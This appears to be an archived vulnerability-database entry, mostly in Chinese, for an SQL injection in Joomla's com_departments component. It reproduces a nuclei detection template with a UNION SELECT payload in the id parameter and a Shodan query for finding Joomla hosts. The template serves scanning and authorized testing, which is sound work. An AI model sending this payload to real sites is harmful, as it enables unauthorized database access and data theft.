---
title: 'joomla-department-sqli: Joomla `departments` - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-department-sqli.yaml
biupoc_url: https://poc.biu.life/ti/yss2iKcmmN8OiazrcfgVcsxYbPXoNCvRS6h4qvWBhsm6JAesh2JmtRr6I5Mz3mCdFw-bdu0GtZl2g3M0N0480Lfe4a1PEL2M
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_department_sqli/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_department_sqli/
- https://s4e.io/tools/joomla-departments-sql-injection-scanner
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# joomla-department-sqli: Joomla `departments` - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yss2iKcmmN8OiazrcfgVcsxYbPXoNCvRS6h4qvWBhsm6JAesh2JmtRr6I5Mz3mCdFw-bdu0GtZl2g3M0N0480Lfe4a1PEL2M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla! `com_departments` parameter contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: joomla-department-sqli

info:
  name: Joomla `departments` - SQL Injection
  author: ritikchaddha
  severity: high
  description: |
    Joomla! `com_departments` parameter contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://github.com/opensec-cn/kunpeng/blob/master/plugin/json/joomla_departments_sqli.json
    - https://github.com/w3bd0gs/cocoworker/blob/master/plugins/beebeeto/poc_2014_0170.py
  classification:
    cwe-id: CWE-89
  metadata:
    max-request: 1
    shodan-query: http.component:"Joomla"
  tags: joomla,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?option=com_departments&id=-1%20UNION%20SELECT%201,md5({{num}}),3,4,5,6,7,8--"

    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'
# digest: 4b0a00483046022100d1087234a8bed4a2529165b9833f95e7237a7f7ffb9e6b98b45a70f63ee3b8ad0221009e9af0be84b81913fc31c343774db56dec64dc3a96facb3131be2027038bf0cb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-department-sqli-joomla-departments-sql-injection.yaml`](../../pocs/2025/2025_joomla-department-sqli-joomla-departments-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-department-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_department_sqli/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_department_sqli/
- https://s4e.io/tools/joomla-departments-sql-injection-scanner
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
